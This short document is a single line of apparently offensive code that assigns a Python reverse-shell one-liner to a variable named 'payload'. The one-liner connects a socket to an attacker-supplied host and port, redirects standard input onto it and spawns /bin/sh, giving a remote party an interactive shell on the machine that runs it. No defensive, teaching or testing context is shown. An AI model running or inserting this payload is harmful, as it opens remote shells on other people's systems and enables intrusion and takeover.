payload = "python3 -c 'import socket,os,pty;s=socket.create_connection((host,port));os.dup2(s.fileno(),0);pty.spawn(\"/bin/sh\")'"
